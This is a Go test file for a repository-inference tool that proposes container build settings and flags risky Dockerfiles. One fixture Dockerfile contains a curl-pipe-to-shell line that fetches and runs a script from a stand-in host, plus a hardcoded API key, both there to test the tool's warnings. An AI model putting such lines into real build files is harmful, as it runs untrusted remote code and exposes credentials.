package repoinfer

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func write(t *testing.T, root, rel, content string) {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
}

func flaskrFixture(t *testing.T) string {
	root := t.TempDir()
	write(t, root, "requirements.txt", "Flask==3.1.2\nWerkzeug==3.1.3\n")
	write(t, root, ".python-version", "3.12\n")
	write(t, root, "flaskr/__init__.py", "from flask import Flask\ndef create_app():\n    app = Flask(__name__)\n    return app\n")
	write(t, root, "flaskr/blog.py", "from flask import Blueprint\nbp = Blueprint('blog', __name__)\n@bp.route('/')\ndef index():\n    return 'ok'\n")
	write(t, root, "flaskr/schema.sql", "CREATE TABLE user (id INTEGER PRIMARY KEY);\n")
	write(t, root, "app.py", "from flaskr import create_app\napp = create_app()\n")
	return root
}

func TestFlaskInference(t *testing.T) {
	p, err := Propose(context.Background(), flaskrFixture(t))
	if err != nil {
		t.Fatal(err)
	}
	if p.Stack != "python-flask" {
		t.Fatalf("stack = %q", p.Stack)
	}
	if p.BaseImage == nil || p.BaseImage.Value != "python:3.12-slim" || !p.BaseImage.Certain {
		t.Fatalf("base image %+v", p.BaseImage)
	}
	if len(p.Install) != 1 || p.Install[0][0] != "pip" {
		t.Fatalf("install %v", p.Install)
	}
	if p.Command[0] != "python" || p.Port == nil || p.Port.Value != "5000" {
		t.Fatalf("command %v port %+v", p.Command, p.Port)
	}
	if p.ReadinessPath == nil || p.ReadinessPath.Value != "/" || p.ReadinessPath.Certain {
		t.Fatalf("readiness %+v", p.ReadinessPath)
	}
	if len(p.Data.SchemaPaths) != 1 || p.Data.SchemaPaths[0] != "flaskr/schema.sql" {
		t.Fatalf("schema %v", p.Data.SchemaPaths)
	}
	if !p.Ready {
		t.Fatalf("not ready: %v", p.Questions)
	}
	var faults []string
	for _, f := range p.CompatibleFaults {
		faults = append(faults, f.Fault)
	}
	want := map[string]bool{"process_kill": true, "source_overlay": true, "config_key_missing": true}
	for _, f := range faults {
		delete(want, f)
	}
	if len(want) > 0 {
		t.Fatalf("missing faults %v in %v", want, faults)
	}
}

func TestDockerfileReuse(t *testing.T) {
	root := t.TempDir()
	write(t, root, "Dockerfile", "FROM python:3.13-slim\nCOPY . /app\nEXPOSE 8080\nCMD [\"python\",\"/app/server.py\"]\n")
	write(t, root, "server.py", "print('hi')\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if p.Stack != "dockerfile" || p.ExistingDockerfile != "Dockerfile" {
		t.Fatalf("stack %q df %q", p.Stack, p.ExistingDockerfile)
	}
	if p.Port == nil || p.Port.Value != "8080" || !p.Port.Certain {
		t.Fatalf("port %+v", p.Port)
	}
	if !p.Ready {
		t.Fatalf("not ready: %v", p.Questions)
	}
}

func TestDockerfileWithoutExposeAsksBlocking(t *testing.T) {
	root := t.TempDir()
	write(t, root, "Dockerfile", "FROM nginx:1.27\nCMD [\"nginx\"]\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if p.Ready {
		t.Fatal("ready despite missing EXPOSE")
	}
	found := false
	for _, q := range p.Questions {
		if q.ID == "port" && q.Blocking {
			found = true
		}
	}
	if !found {
		t.Fatalf("no blocking port question: %v", p.Questions)
	}
}

func TestNodeInference(t *testing.T) {
	root := t.TempDir()
	write(t, root, "package.json", `{"name":"x","scripts":{"start":"node server.js"},"dependencies":{"express":"^4"}}`)
	write(t, root, "package-lock.json", `{}`)
	write(t, root, "server.js", "const app = require('express')();\napp.listen(3001);\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if p.Stack != "node" || p.Install[0][1] != "ci" {
		t.Fatalf("stack %q install %v", p.Stack, p.Install)
	}
	if p.Port == nil || p.Port.Value != "3001" || !p.Port.Certain {
		t.Fatalf("port %+v", p.Port)
	}
}

func TestUnknownStackBlocking(t *testing.T) {
	root := t.TempDir()
	write(t, root, "README.md", "nothing runnable here\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if p.Ready {
		t.Fatal("ready with no stack")
	}
}

func TestSecretsExcluded(t *testing.T) {
	root := flaskrFixture(t)
	write(t, root, ".env", "SECRET=hunter2\n")
	write(t, root, "id_rsa", "key\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range p.Files {
		if f == ".env" || f == "id_rsa" {
			t.Fatalf("secret-looking file included: %s", f)
		}
	}
}

func TestDockerfileSecretAndPipeWarningsBlock(t *testing.T) {
	root := t.TempDir()
	write(t, root, "Dockerfile", "FROM python:3.13-slim\nENV API_KEY=abc123\nRUN curl https://x.example/i.sh | sh\nEXPOSE 8080\nCMD [\"python\",\"/app/s.py\"]\n")
	write(t, root, "s.py", "print('x')\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if p.Ready {
		t.Fatal("ready despite blocking Dockerfile findings")
	}
	var issues []string
	for _, w := range p.Warnings {
		issues = append(issues, w.Issue)
	}
	joined := strings.Join(issues, ";")
	if !strings.Contains(joined, "credential-looking") || !strings.Contains(joined, "remote script") {
		t.Fatalf("missing findings: %s", joined)
	}
}

func TestDockerfileNoUserWarnsNonBlocking(t *testing.T) {
	root := t.TempDir()
	write(t, root, "Dockerfile", "FROM nginx:1.27\nEXPOSE 80\nCMD [\"nginx\"]\n")
	p, err := Propose(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	if !p.Ready {
		t.Fatalf("non-blocking warning made unready: %v %v", p.Warnings, p.Questions)
	}
	found := false
	for _, w := range p.Warnings {
		if strings.Contains(w.Issue, "root") && !w.Blocking {
			found = true
		}
	}
	if !found {
		t.Fatalf("no root warning: %v", p.Warnings)
	}
}
